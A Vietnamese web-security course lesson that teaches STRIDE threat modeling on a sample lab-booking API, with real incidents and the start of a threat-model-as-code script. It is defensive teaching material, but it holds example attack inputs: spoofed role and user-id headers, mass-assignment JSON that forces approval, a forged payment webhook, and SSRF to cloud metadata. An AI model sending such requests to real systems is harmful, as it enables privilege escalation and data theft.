<p>Khi nhìn vào sơ đồ DFD và tự hỏi "Điều gì có thể sai hỏng?", người mới rất dễ bị bí ý tưởng. Năm <strong>1999</strong>, hai kỹ sư tại Microsoft là <strong>Loren Kohnfelder</strong> và <strong>Praerit Garg</strong> đã đề xuất mô hình <strong>STRIDE</strong> (sau đó đưa vào quy trình phát triển phần mềm an toàn Microsoft SDL và được Adam Shostack phổ biến rộng rãi) — từ viết tắt gồm 6 chữ cái buộc bạn rà soát có hệ thống đủ sáu nhóm sự cố bảo mật cốt lõi.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-2-mo-hinh-de-doa-a2.webp" alt="Sáu biểu tượng tròn xếp quanh chiếc khiên bảo vệ máy chủ web tượng trưng cho sáu nhóm mối đe doạ STRIDE: mặt nạ giả mạo, cờ-lê sửa tài liệu, biên lai bị xé, kính lúp nhìn trộm phong bì niêm phong, đồng hồ cát bị tắc nghẽn dòng gói tin, và chìa khoá nhỏ biến thành vương miện."></p>
<p>Mỗi chữ cái trong STRIDE là mặt đối lập trực tiếp của một tính chất bảo mật nền tảng (gồm bộ ba CIA đã học ở Bài 0.8: Bí mật, Toàn vẹn, Sẵn sàng, cộng thêm Xác thực, Chống chối bỏ và Phân quyền). Dưới đây là bản đồ nối từng chữ với ví dụ đời thường và đúng chương học bạn sẽ làm chủ nó trong khoá này:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">S</span><div class="lz-nbody"><div class="lz-ntitle">Spoofing (Giả mạo danh tính) — đóng giả thành người hoặc hệ thống khác</div><div class="lz-nsub"><strong>Phá vỡ: Authentication (Xác thực).</strong> <em>Ví dụ đời thường:</em> cầm thẻ giảng viên photocopy để bước vào phòng máy. <em>Trên web:</em> giả cookie/JWT, đánh cắp mật khẩu, tin header <code>x-user-id</code> từ client, chiếm tài khoản trước qua OAuth (pre-account hijacking), giả mạo yêu cầu CSRF từ trang khác. <em>Học sâu ở:</em> <a href="/courses/web-security/learn?lessonSlug=sec-4-1-mat-khau">Ch 4 (Xác thực &amp; Phiên)</a> và <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Ch 5 (CSRF)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">T</span><div class="lz-nbody"><div class="lz-ntitle">Tampering (Can thiệp dữ liệu) — sửa đổi dữ liệu hoặc mã khi không được phép</div><div class="lz-nsub"><strong>Phá vỡ: Integrity (Toàn vẹn).</strong> <em>Ví dụ đời thường:</em> viết thêm một số 0 vào phiếu thu giấy sau khi thu ngân đã ký. <em>Trên web:</em> SQL/NoSQL/Command injection, gán hàng loạt (mass assignment — nhét thêm <code>status: "approved"</code> hoặc <code>price: 0</code>), khai sai kiểu tệp khi tải lên, sửa gói webhook không có chữ ký. <em>Học sâu ở:</em> <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Ch 1 (Injection)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Ch 3 (Mass Assignment)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Ch 6 (Upload)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">R</span><div class="lz-nbody"><div class="lz-ntitle">Repudiation (Chối bỏ hành động) — làm xong rồi cãi "tôi không làm" vì thiếu bằng chứng</div><div class="lz-nsub"><strong>Phá vỡ: Non-repudiation / Auditability (Chống chối bỏ / Truy vết).</strong> <em>Ví dụ đời thường:</em> ai đó xoá lịch thi trên máy chung dùng mật khẩu chung, rồi không ai chứng minh được ai xoá lúc nào. <em>Trên web:</em> thiếu nhật ký kiểm toán (audit log) khi duyệt đơn, đổi vai trò, xoá dữ liệu hay đăng nhập; log không ghi mã người thực hiện hoặc bị ghi đè. <em>Học sâu ở:</em> <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Ch 9 (Ghi log &amp; Giám sát)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">I</span><div class="lz-nbody"><div class="lz-ntitle">Information Disclosure (Lộ lọt thông tin) — để lộ dữ liệu bí mật hay riêng tư cho người không có quyền</div><div class="lz-nsub"><strong>Phá vỡ: Confidentiality (Bí mật).</strong> <em>Ví dụ đời thường:</em> để quên bảng điểm sinh viên ngửa mặt lên trên máy in ngoài hành lang. <em>Trên web:</em> IDOR (đọc <code>/bookings/102</code> của người khác), lộ khoá API trong Git hay <code>NEXT_PUBLIC_*</code>, trả nguyên dấu vết lỗi (stack trace) ở mã HTTP 500, đi ngược thư mục (path traversal), SSRF đọc metadata cloud. <em>Học sâu ở:</em> <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Ch 3 (IDOR)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Ch 6 (SSRF)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Ch 7 (Bí mật)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">D</span><div class="lz-nbody"><div class="lz-ntitle">Denial of Service (Từ chối dịch vụ — DoS) — làm hệ thống chậm, treo hoặc sập</div><div class="lz-nsub"><strong>Phá vỡ: Availability (Sẵn sàng).</strong> <em>Ví dụ đời thường:</em> một đám đông cố tình đứng chắn kín cửa tiệm khiến khách thật không bước vào được. <em>Trên web:</em> gửi JSON nặng 500 MB làm tràn RAM Node.js, bắn dồn dập vào <code>/login</code> hay API tìm kiếm nặng mà không có rate limit, biểu thức chính quy bị kẹt (ReDoS), làm đầy ổ đĩa/R2 bằng tệp rác không dọn. <em>Học sâu ở:</em> <a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Ch 4 (Rate limit)</a> và <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Ch 6 (ReDoS &amp; Giới hạn tải)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">E</span><div class="lz-nbody"><div class="lz-ntitle">Elevation of Privilege (Leo thang đặc quyền) — giành được quyền cao hơn mức được cấp</div><div class="lz-nsub"><strong>Phá vỡ: Authorization (Phân quyền).</strong> <em>Ví dụ đời thường:</em> sinh viên cầm chìa khoá phòng học thường nhưng lại mở được két của hiệu trưởng. <em>Trên web:</em> người dùng thường gọi thẳng <code>POST /bookings/101/approve</code> hay <code>/admin/users</code> vì chỉ ẩn nút ở React mà không chặn ở server, nhét <code>role: "admin"</code>, XSS trộm phiên admin, hoặc RCE chạy lệnh hệ điều hành. <em>Học sâu ở:</em> <a href="/courses/web-security/learn?lessonSlug=sec-3-2-vai-tro">Ch 3 (RBAC)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Ch 2 (XSS)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Ch 1 (Command Injection)</a>.</div></div></div>
</div>

<h4>Thực hành trọn vẹn 20 phút mô hình hoá mối đe doạ trên LabFlow</h4>
<p>Giả sử nhóm bạn sắp code ba đường dẫn cho <strong>LabFlow</strong> (API đặt phòng lab ở trường): <code>POST /api/bookings</code> (sinh viên tạo đơn đặt phòng), <code>GET /api/bookings/:id</code> (xem chi tiết đơn), và <code>POST /api/bookings/:id/approve</code> (giảng viên duyệt đơn). Đây chính xác là bảng STRIDE 6 dòng mà nhóm bạn lập ra được trong 20 phút trên bảng trắng hoặc trong tệp <code>docs/threat-model.md</code>:</p>
<table>
  <thead>
    <tr><th>STRIDE</th><th>Mối đe doạ cụ thể trên LabFlow</th><th>Tài sản bị hại</th><th>Biện pháp giảm thiểu (chốt chặn kỹ thuật)</th><th>Tiêu chí test kiểm chứng</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>S</strong> · Giả mạo</td><td>Người gọi gửi giả <code>x-user-id: dr_minh</code> hoặc sửa cookie/token không ký</td><td>Tính đúng đắn việc duyệt phòng</td><td>Xác thực phiên/JWT có chữ ký từ máy chủ (HMAC/bất đối xứng) bằng <code>timingSafeEqual</code>; bỏ qua header tự khai</td><td>Token giả trả <code>401</code></td></tr>
    <tr><td><strong>T</strong> · Can thiệp</td><td>Sinh viên gửi <code>{"hours": -5, "status": "approved", "ownerId": "dr_minh"}</code> vào <code>POST /api/bookings</code></td><td>Dữ liệu đặt phòng &amp; trạng thái duyệt</td><td>Danh sách trắng trường nhận (<code>room</code>, <code>hours</code>); kiểm miền giá trị (1–4); lấy <code>ownerId</code> từ phiên và ép <code>status = "pending"</code></td><td>Giờ âm → <code>400</code>; trường <code>status</code> nhét thêm bị bỏ qua</td></tr>
    <tr><td><strong>R</strong> · Chối bỏ</td><td>Ai đó duyệt hoặc huỷ đơn đặt phòng rồi sau đó chối "tôi chưa từng bấm"</td><td>Khả năng truy vết &amp; trách nhiệm</td><td>Ghi log kiểm toán có cấu trúc (<code>actorId</code>, <code>action</code>, <code>targetId</code>, thời gian), tuyệt đối không ghi token hay mật khẩu</td><td>Lệnh duyệt sinh ra 1 dòng audit log đúng <code>actorId</code></td></tr>
    <tr><td><strong>I</strong> · Lộ thông tin</td><td>Sinh viên <code>an</code> gọi <code>GET /api/bookings/102</code> của <code>binh</code> chứa ghi chú đồ án riêng</td><td>Dữ liệu người dùng &amp; nghiệp vụ</td><td>Kiểm chủ sở hữu hoặc vai trò giảng viên ở mọi lần đọc; trả mã lỗi gọn (không lộ stack trace)</td><td>Không phải chủ đọc đơn trả <code>403</code></td></tr>
    <tr><td><strong>D</strong> · Từ chối dịch vụ</td><td>Bot gửi JSON nặng nhiều megabyte hoặc bắn vòng lặp liên tục vào API đặt phòng</td><td>Thời gian chạy API &amp; ngân sách VPS</td><td>Giới hạn kích thước body chặt (<code>413</code>) và giới hạn tần suất theo IP/tài khoản (<code>429</code>)</td><td>Body quá cỡ → <code>413</code>; vượt ngưỡng gọi → <code>429</code></td></tr>
    <tr><td><strong>E</strong> · Leo thang đặc quyền</td><td>Sinh viên đã đăng nhập gửi thêm <code>x-user-role: lecturer</code> vào <code>POST /api/bookings/101/approve</code></td><td>Trạng thái duyệt phòng</td><td>Đọc vai trò hoàn toàn từ phiên đã xác thực/CSDL ở máy chủ, không bao giờ đọc từ header hay body</td><td>Sinh viên gọi approve trả <code>403</code></td></tr>
  </tbody>
</table>

<h4>Xếp ưu tiên mối đe doạ trong 3 phút (Tác động × Khả năng xảy ra)</h4>
<p>Với một tính năng thật, bảng STRIDE dễ ra 10–15 dòng — quá nhiều để vá hết cùng lúc trong một sprint ngắn. Thay vì tranh cãi chấm điểm số, hãy chấm nhanh từng dòng theo 3 mức <strong>Cao / Vừa / Thấp</strong> cho <strong>Tác động</strong> (độ nhạy của tài sản bị hại) và <strong>Khả năng xảy ra</strong> (mức độ dễ khai thác). Dưới đây là ví dụ chấm 3 dòng tiêu biểu của LabFlow:</p>
<table>
  <thead>
    <tr><th>Mối đe doạ STRIDE trên LabFlow</th><th>Tác động</th><th>Khả năng</th><th>Mức ưu tiên &amp; lý do chọn xử lý theo thứ tự này</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>[E] Leo thang đặc quyền:</strong> sinh viên gửi giả <code>x-user-role: lecturer</code> vào <code>POST /api/bookings/:id/approve</code></td><td><strong>Cao</strong></td><td><strong>Cao</strong></td><td><strong>P0 · Xử lý đầu tiên:</strong> bất kỳ sinh viên nào đã đăng nhập cũng sửa 1 header trong vài giây để tự duyệt phòng; chỉ mất ~5 dòng kiểm vai trò ở server là cắt được rủi ro lớn nhất ngay lập tức.</td></tr>
    <tr><td><strong>[D] Từ chối dịch vụ:</strong> không giới hạn kích thước body và tần suất gọi trên <code>/api/bookings</code></td><td><strong>Vừa</strong></td><td><strong>Vừa</strong></td><td><strong>P1 · Chặn trước khi ra mắt:</strong> không lộ dữ liệu riêng tư nhưng một vòng lặp lỗi ở frontend hoặc script spam vẫn làm treo VPS đúng ngày bảo vệ; thêm giới hạn body (<code>413</code>) và rate limit theo tài khoản (<code>429</code>) rất nhanh gọn ở middleware.</td></tr>
    <tr><td><strong>[R] Chối bỏ:</strong> chưa đẩy log ra kho chống sửa bên ngoài (SIEM) — mới ghi audit log có cấu trúc cục bộ khi <code>approve</code></td><td><strong>Thấp</strong></td><td><strong>Thấp</strong></td><td><strong>P2 · Lên lịch làm sau:</strong> audit log có cấu trúc ở server cho các hành động nhạy cảm đã đủ cho bản MVP nội bộ trường học; việc đẩy log bất biến sang SIEM có thể đợi tới khi hệ thống xử lý bài thi hay thanh toán.</td></tr>
  </tbody>
</table>
<p><strong>Quy tắc bỏ túi:</strong> giải quyết toàn bộ dòng <strong>Cao × Cao</strong> và <strong>Cao × Vừa</strong> trước (thường tự nhiên lọc ra đúng 3–6 mối đe doạ hàng đầu), gộp các chốt chặn <strong>Vừa × Vừa</strong> dễ làm trong cùng sprint, còn các dòng <strong>Thấp × Thấp</strong> thì ghi thành đầu việc làm sau hoặc ghi nhận rõ là rủi ro tạm chấp nhận.</p>

<h4>Bốn cách ứng phó với một mối đe doạ (Bước 3 của Shostack)</h4>
<p>Không phải mối đe doạ nào cũng xử lý giống nhau. Khi một mối đe doạ nằm trên bảng, đội kỹ thuật chọn một trong bốn hướng xử lý rõ ràng (nhóm <strong>META</strong> trong quản trị rủi ro):</p>
<ul>
  <li><strong>Giảm thiểu (Mitigate):</strong> thêm chốt chặn kỹ thuật để cuộc tấn công thất bại hoặc giảm tối đa thiệt hại — ví dụ truy vấn tham số hoá, kiểm chủ sở hữu, rate limit hay xác thực HMAC. Đây là lựa chọn phổ biến nhất của lập trình viên.</li>
  <li><strong>Loại bỏ (Eliminate):</strong> bỏ hẳn tính năng rủi ro để thu hẹp bề mặt tấn công — ví dụ không làm tính năng "tải ảnh từ URL bất kỳ" thì nguy cơ SSRF biến mất với chi phí bảo trì bằng 0.</li>
  <li><strong>Chuyển giao (Transfer):</strong> giao phần rủi ro cực nặng cho nhà cung cấp chuyên nghiệp đã được kiểm toán — ví dụ dùng trang thanh toán của Stripe/VNPay thay vì tự lưu số thẻ tín dụng trên VPS của mình (lưu ý: bạn chuyển rủi ro lưu thẻ, <em>chứ không</em> chuyển trách nhiệm xác thực chữ ký webhook!).</li>
  <li><strong>Chấp nhận (Accept):</strong> với rủi ro tác động rất nhỏ và xác suất rất thấp mà chi phí vá cao hơn nhiều lần thiệt hại, ghi rõ bằng văn bản <em>vì sao</em> chấp nhận và ai phê duyệt — tuyệt đối không "lờ đi trong im lặng" với lỗi nghiêm trọng.</li>
</ul>

<h4>Biến thể nâng cao mà phỏng vấn hay hỏi</h4>
<p>Khi đã vững STRIDE cơ bản, hai ý nâng cao dưới đây sẽ giúp câu trả lời đi thực tập/phỏng vấn của bạn vượt hẳn mặt bằng chung:</p>
<ul>
  <li><strong>STRIDE-per-Element so với STRIDE-per-Interaction:</strong> Ở mức cơ bản (<em>STRIDE-per-Element</em> — theo từng phần tử), bạn kiểm riêng từng ô trên DFD (chẳng hạn Kho dữ liệu chủ yếu xoay quanh T, R, I, D). Ở mức sâu hơn (<em>STRIDE-per-Interaction</em> — theo tương tác), bạn soi chỗ <em>hai tính năng hoặc hai mũi tên gặp nhau qua ranh giới</em> — như "đăng nhập OAuth gặp tài khoản email/mật khẩu chưa xác thực" hay "luồng upload ký sẵn gặp cron dọn dẹp tự động". Rất nhiều lỗ hổng hiểm hóc ngoài đời nằm ở <em>điểm giao nhau</em> chứ không nằm trong một hàm đứng lẻ.</li>
  <li><strong>Các khung bổ trợ ngoài STRIDE:</strong> Bạn chưa cần học thuộc ngay, chỉ cần biết khi đi làm nghe nhắc tới: <strong>Attack Trees (Cây tấn công)</strong> (vẽ chuỗi nhiều bước kẻ xấu nối lại để đạt một mục tiêu như chiếm quyền admin), <strong>LINDDUN</strong> (bộ chữ cái giống STRIDE nhưng chuyên cho rủi ro <em>quyền riêng tư / privacy</em> — hợp đọc kèm khoá <a href="/courses/privacy-data-law">Privacy &amp; Data Protection Law</a>), <strong>PASTA</strong> (quy trình 7 bước gắn chặt rủi ro kinh doanh cho đội bảo mật lớn), và <strong>DREAD</strong> (hệ thống chấm điểm số cũ của Microsoft mà sau này chính Microsoft khuyến nghị bỏ dùng vì cả đội hay cãi nhau xem lỗi này "7 điểm hay 8 điểm" thay vì đi vá nó).</li>
</ul>

<h3>Góc kẻ xấu: sự cố thật quốc tế và lỗi dự án sinh viên mà 20 phút mô hình hoá đã có thể chặn</h3>
<p>Mô hình hoá mối đe doạ không phải giấy tờ hàn lâm. Hãy soi lại ba sự cố có thật, có nguồn chính thống dưới đúng lăng kính <strong>Tài sản, Bề mặt tấn công, Ranh giới tin cậy và STRIDE</strong>:</p>
<ul>
  <li><strong>Sự cố lộ token "View As" của Facebook (tháng 9/2018 — nguồn: thông báo chính thức Facebook Newsroom / Engineering ngày 28/09 và 12/10/2018):</strong> Đây là ví dụ sách giáo khoa về <strong>A06:2025 Insecure Design</strong> và <strong>STRIDE-per-Interaction</strong>. Ba tính năng tưởng riêng rẽ — <em>View As</em> (xem trang cá nhân dưới góc nhìn người khác), trình tải video chúc mừng sinh nhật ra mắt tháng 7/2017, và bản cập nhật trình tải video tháng 9/2018 — va chạm ở một tương tác ngoài dự kiến. Khi dùng <em>View As</em> tại bài đăng mà trình tải video đáng lẽ không được xuất hiện, nó lại sinh ra access token hợp lệ của chính <em>người bị xem</em> (<strong>S — Giả mạo</strong> + <strong>I — Lộ thông tin</strong>). Facebook ban đầu cảnh báo gần 50 triệu tài khoản có nguy cơ và sau điều tra (12/10/2018) xác nhận kẻ tấn công đã đánh cắp access token của khoảng <strong>30 triệu</strong> tài khoản (truy cập thông tin trên khoảng 29 triệu tài khoản). <em>Cách phòng:</em> mỗi khi một thay đổi mới chạm vào tính năng xác thực hay "xem dưới góc nhìn người khác", phải chạy lại mô hình hoá 20 phút và đặt chốt chặn sinh token ngay tại dịch vụ cấp token.</li>
  <li><strong>Capital One (2019 — nguồn: công bố Capital One và Bộ Tư pháp Hoa Kỳ DOJ):</strong> Nhìn lại sự cố đã gặp ở Bài 0.8 bằng con mắt DFD, điểm chết nằm ở một <strong>ranh giới tin cậy chiều gọi ra bị bỏ sót</strong>. Tường lửa ứng dụng web (WAF) cấu hình sai đã cho phép yêu cầu <strong>SSRF</strong> (giả mạo yêu cầu từ phía máy chủ) từ internet chạm tới dịch vụ metadata nội bộ AWS EC2 tại <code>169.254.169.254</code> để lấy thông tin xác thực tạm thời của quyền IAM (<strong>I — Lộ thông tin</strong> + <strong>E — Leo thang đặc quyền</strong>). <em>Cách phòng:</em> vẽ mũi tên gọi ra ngoài từ máy chủ thành ranh giới tin cậy trên DFD, bật AWS IMDSv2 (yêu cầu phiên cho metadata) và cấp quyền tối thiểu cho vai trò EC2 (Chương 6).</li>
  <li><strong>MOVEit Transfer (2023 — CVE-2023-34362, nguồn: NVD &amp; khuyến cáo CISA):</strong> Một ứng dụng chuyên truyền tệp nhạy cảm nắm giữ tài sản giá trị cực cao nhưng lại phơi bề mặt web trực tiếp ra internet. Một lỗ hổng SQL injection (<strong>T — Can thiệp</strong> + <strong>I — Lộ thông tin</strong> + <strong>E — Leo thang đặc quyền</strong>) đã cho phép kẻ tấn công đánh cắp tệp nhạy cảm của hàng nghìn tổ chức (theo các khuyến cáo và báo cáo sự cố công khai). <em>Cách phòng:</em> bảo vệ tài sản độ nhạy cao bằng truy vấn tham số hoá chặt chẽ (Chương 1), thu hẹp tối đa bề mặt phơi ra công khai và vá khẩn cấp (Chương 8).</li>
</ul>

<div class="note-ct"><strong>Soi lại ba sự cố thật từ một dự án sinh viên đang chạy thực tế dưới lăng kính STRIDE:</strong>
<p>Nhớ lại sổ lỗi nội bộ có thật của một dự án sinh viên ở Bài 0.8 và 0.9 (giữ ẩn danh, kể đúng mức nghiêm trọng ghi nhận). Hãy xem chỉ một vòng DFD + STRIDE 20 phút <em>trước khi viết code</em> đã có thể bắt gọn cả ba lỗi này thế nào:</p>
<ul>
  <li><strong>Tải tệp bằng URL ký sẵn lên R2 (14/11/2026 — tái hiện trên lab, chưa thấy khai thác trên production):</strong> Hai luồng tạo URL ký sẵn ký nguyên <code>Content-Type</code> do client khai (cho phép tải tệp chủ động HTML/SVG/JS vào chung bucket media), còn tuyến <code>/files/upload/presign-r2/complete</code> chấp nhận mọi object key khớp regex video mà không kiểm chủ sở hữu — khiến người gọi có thể xếp hàng chờ xoá nhầm object của người khác khi cron dọn dẹp chạy. <em>STRIDE bắt lỗi:</em> kẻ ranh giới tin cậy quanh presign và <code>complete</code> lập tức báo động <strong>[T] Can thiệp</strong> (tin <code>Content-Type</code> từ client), <strong>[E] Leo thang đặc quyền</strong> (tác động lên object key của người khác) và <strong>[D] Từ chối dịch vụ</strong> (tệp quá cỡ bị từ chối nhưng nằm rác vĩnh viễn trên kho).</li>
  <li><strong>Đổi mật khẩu &amp; đối chiếu <code>roleVersion</code> (15/11/2026):</strong> Khi đổi mật khẩu hoặc đổi vai trò, hệ thống đã tăng số <code>roleVersion</code> trong CSDL, nhưng các middleware REST và <code>/auth/refresh</code> lại không đọc <code>roleVersion</code> để so với JWT — làm token cũ hoặc bị lộ vẫn sống và gia hạn được tới 30 ngày. <em>STRIDE bắt lỗi:</em> hỏi câu <strong>[S] Giả mạo / [E] Leo thang đặc quyền</strong> trên mũi tên kiểm tra token ("nếu người dùng vừa đổi mật khẩu hay bị hạ quyền 5 phút trước thì sao?") sẽ lòi ngay chỗ thiếu đối chiếu thu hồi phiên.</li>
  <li><strong>Gộp tài khoản OAuth vào tài khoản chưa xác thực (15/11/2026 — phát hiện khi đọc rà soát mã, chưa ghi nhận bị khai thác thực tế):</strong> Khi chủ thật của email đăng nhập Google/Facebook/Apple, luồng gộp đánh dấu <code>emailVerified: true</code> nhưng giữ nguyên mật khẩu của kẻ đã đăng ký trước đó. <em>STRIDE bắt lỗi:</em> kiểm <em>STRIDE-per-Interaction</em> tại điểm giao "đăng nhập OAuth gặp tài khoản nội bộ chưa xác thực" sẽ báo ngay <strong>[S] Giả mạo</strong> (chiếm tài khoản trước) và yêu cầu xoá <code>password: null</code> khi gộp.</li>
</ul>
</div>

<p>Thử đặt câu hỏi <strong>"nếu… thì sao?"</strong> ngay cho đồ án nhóm SWP391 hoặc kỳ thực tập OJT sắp tới của bạn:</p>
<ul>
  <li><strong>Nếu</strong> nhóm bạn thêm một endpoint nhận webhook thanh toán VNPay hoặc MoMo (<code>POST /api/payments/webhook</code>) mà quên kẻ ranh giới tin cậy từ internet vào tuyến đó thì sao? Bất kỳ ai ngoài mạng cũng có thể gửi JSON giả <code>status: "PAID"</code> (<strong>[S] Giả mạo</strong> + <strong>[T] Can thiệp</strong>) nếu bạn không kiểm chữ ký mật mã HMAC và đối chiếu lại đúng số tiền đơn hàng trên máy chủ (xem thêm khoá <a href="/courses/online-payments">Online Payments</a>).</li>
  <li><strong>Nếu</strong> bạn làm nút "Xuất hoá đơn PDF" bằng cách gửi nguyên chuỗi HTML từ trình duyệt lên dịch vụ Chrome không giao diện (Puppeteer) trên server thì sao? Đi theo sơ đồ DFD sẽ lộ ngay <strong>[I] Lộ thông tin</strong> và <strong>[E] Leo thang đặc quyền</strong> (SSRF hoặc đọc tệp cục bộ qua thẻ HTML chèn vào) — thiết kế đúng chỉ gửi <code>invoiceId</code> và dựng HTML hoàn toàn trên server.</li>
  <li><strong>Nếu</strong> bạn thêm tính năng "Lấy ảnh đại diện từ đường link người dùng dán" mà không vẽ mũi tên gọi ra ngoài từ máy chủ? Một vòng STRIDE nhanh sẽ chặn được <strong>[I] Lộ thông tin</strong> (SSRF chọc vào Redis nội bộ hay metadata cloud) và <strong>[D] Từ chối dịch vụ</strong> (trỏ server tải một tệp video 10 GB làm treo tiến trình).</li>
</ul>

<h4>Cách làm TƯỞNG LÀ ĐỦ (CHƯA ĐỦ) so với cách làm ĐÚNG</h4>
<table>
  <thead>
    <tr><th>Cách làm TƯỞNG LÀ ĐỦ (CHƯA ĐỦ)</th><th>Vì sao thất bại trong dự án thật</th><th>Cách làm ĐÚNG trong thực tế</th></tr>
  </thead>
  <tbody>
    <tr><td>Viết một bản Word dài 20 trang đầu năm để đối phó rồi cất vào Google Drive</td><td>Kiến trúc đổi sau mỗi sprint; tài liệu cũ không bắt được route mới hay tương tác giữa hai tính năng mới</td><td>Chạy nhanh <strong>15–20 phút</strong> cho từng tính năng lớn/RFC và lưu bảng Markdown ngắn ngay trong repo cạnh mã nguồn</td></tr>
    <tr><td>Chỉ chạy công cụ quét tự động (<code>npm audit</code>, ZAP) sát ngày ra mắt</td><td>Máy quét bắt được CVE đã biết và lỗi cú pháp, không thấy lỗi thiếu kiểm chủ sở hữu hay lỗi gộp OAuth</td><td>Kết hợp <strong>mô hình hoá ở pha thiết kế</strong> (chặn A06:2025 Insecure Design) với test tự động và máy quét (Chương 10)</td></tr>
    <tr><td>Liệt kê 30 mối đe doạ chung chung ("hacker tấn công CSDL") không có ưu tiên hay người làm</td><td>Cả nhóm bị ngợp, chẳng ai sửa gì rồi bỏ quên luôn tài liệu</td><td>Xếp hạng theo <strong>độ nhạy tài sản × khả năng xảy ra</strong>, chọn 3–6 mối đe doạ hàng đầu và biến thành ticket + test</td></tr>
    <tr><td>Đẩy hết cho đội Bảo mật rà soát 2 ngày trước khi phát hành</td><td>Đổi thiết kế hỏng trước hạn chót 2 ngày cực kỳ đau đớn, rất dễ bị hoãn hoặc bỏ qua</td><td>Lập trình viên tự quét STRIDE 20 phút lúc thiết kế; đội Bảo mật rà sớm các điểm rủi ro cao</td></tr>
    <tr><td>Tin rằng có HTTPS, JWT hoặc ẩn nút trong React là route đã an toàn</td><td>Không thứ nào ngăn được người đã đăng nhập tự sửa JSON hay gọi thẳng endpoint không kiểm quyền</td><td>Kẻ rõ từng <strong>ranh giới tin cậy</strong> và áp đủ xác thực, phân quyền, danh sách trắng đầu vào và audit log ở server</td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Tuần 1 nhóm mình đã làm Threat Model rồi, nên từ giờ tới lúc bảo vệ đồ án / năm sau khỏi đụng tới nữa."</strong> Phần lớn lỗi thiết kế nguy hiểm không xuất hiện ở ngày đầu tiên — chúng lén lọt vào ở Sprint 4 khi ai đó thêm "Đăng nhập Google", nút "Chia sẻ công khai qua link", luồng tải tệp ký sẵn hoặc job dọn dẹp chạy nền (đúng như vụ va chạm View As + trình tải video của Facebook 2018). Hãy coi bản mô hình hoá là một <strong>tờ ghi chú sống dài 1 trang</strong>: hễ có pull request thêm điểm vào mới, đụng vào đăng nhập/phân quyền, xử lý tệp/thanh toán hay nối thêm dịch vụ bên ngoài, hãy bỏ ra 10 phút cập nhật DFD và quét lại STRIDE.</p></div>

<h3>Chạy thử từng bước: biến bảng STRIDE thành mã Node.js chạy thật, phá thử, vá ngay và khoá bằng test</h3>
<p>Mô hình hoá mối đe doạ chỉ đọng lại khi bạn thấy nó tóm được lỗi thật trong mã chạy được. Hãy nhớ <strong>luật đạo đức từ Bài 0.8 và 0.1</strong>: cả ba chương trình dưới đây chạy <strong>100% cục bộ trong tiến trình Node.js trên chính máy bạn</strong> (dùng đối tượng <code>Request</code> với địa chỉ cục bộ <code>http://127.0.0.1</code> và dữ liệu trong bộ nhớ — không gửi bất kỳ gói tin nào ra mạng ngoài). Tuyệt đối không chạy payload tấn công, giả mạo header hay script bắn request liên tục vào bất kỳ trang web, API hay máy chủ nào bạn không sở hữu hoặc không có văn bản cho phép.</p>
<p>Cả ba tệp chạy trên <strong>Node.js 22+</strong> (Mac, Windows hoặc Linux), <strong>không cần cài bất kỳ gói ngoài nào</strong> và <strong>không cần cờ thử nghiệm</strong> — chỉ dùng các mô-đun có sẵn: Web Standard <code>Request</code>/<code>Response</code>, <code>node:crypto</code>, <code>node:url</code> và <code>node:test</code>.</p>

<h4>Bước 1 — Chạy kiểm tra "Mô hình hoá mối đe doạ bằng mã" (Threat Model as Code) trên bề mặt LabFlow</h4>
<p>Lưu đoạn mã sau thành tệp <code>01-ban-do-be-mat-va-stride.mjs</code> và chạy <code>node 01-ban-do-be-mat-va-stride.mjs</code>. Thay vì để bản mô hình nằm phủ bụi trong slide, khoảng 90 dòng Node.js gọn nhẹ này khai báo <strong>tài sản</strong>, <strong>ranh giới tin cậy</strong> và <strong>điểm vào</strong> của LabFlow, rồi chạy bộ luật STRIDE mini trước và sau khi bổ sung chốt chặn:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 1: Mô hình hoá mối đe doạ bằng mã (Threat Model as Code) cho LabFlow (Node 22+, không gói ngoài).</span>
<span class="tok-comment">// Nối Tài sản -&gt; Bề mặt tấn công (qua Ranh giới tin cậy) -&gt; Báo cáo khoảng trống STRIDE.</span>

const labFlowModel = {
  appName: 'LabFlow (University Lab Booking API)',
  trustBoundary: 'Internet (Browser / Mobile Client) -&gt; API Server',
  assets: [
    { id: 'session_secret', name: 'Session signing secret', sensitivity: 'CRITICAL' },
    { id: 'booking_records', name: 'Lab booking records &amp; notes', sensitivity: 'HIGH' },
    { id: 'approval_state', name: 'Booking approval integrity', sensitivity: 'HIGH' },
    { id: 'api_availability', name: 'API uptime &amp; rate budget', sensitivity: 'MEDIUM' },
  ],
  entryPoints: [
    {
      route: 'POST /api/bookings',
      touches: ['booking_records', 'approval_state', 'api_availability'],
      acceptsBody: true,
      sensitiveAction: true,
      controls: ['signed_session'], <span class="tok-comment">// Thiếu: input_allowlist, rate_limit, audit_log</span>
    },
    {
      route: 'GET /api/bookings/:id',
      touches: ['booking_records', 'api_availability'],
      acceptsBody: false,
      sensitiveAction: false,
      controls: ['signed_session'], <span class="tok-comment">// Thiếu: owner_check, rate_limit</span>
    },
    {
      route: 'POST /api/bookings/:id/approve',
      touches: ['approval_state', 'api_availability'],
      acceptsBody: false,
      sensitiveAction: true,
      controls: [], <span class="tok-comment">// Thiếu: signed_session, server_role_check, audit_log, rate_limit</span>
    },
  ],
};

